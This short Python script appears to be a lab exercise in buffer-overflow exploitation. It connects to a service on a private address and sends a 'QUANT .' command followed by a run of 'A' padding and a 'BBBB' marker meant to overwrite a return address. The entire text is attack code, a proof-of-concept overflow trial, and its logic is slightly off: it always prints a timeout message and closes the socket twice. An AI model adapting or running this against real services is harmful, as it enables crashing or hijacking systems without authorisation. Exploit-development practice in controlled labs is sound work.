import socket
host = '192.168.198.168'
port = 20025
length = 53
MY_ADDR = "BBBB"

client_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
client_socket.settimeout(3)
client_socket.connect((host,port))
msg = client_socket.recv(1024)
print(msg)

bad_str = "QUANT ." +("A"*length) + MY_ADDR + "\r\n"
client_socket.send(bad_str.encode())
msg = client_socket.recv(1024)
print("Trial #"+str(length)+": "+msg.decode())
client_socket.close()

print("Trial #"+str(length)+": Timeout, Buffer Overflow")
client_socket.close()

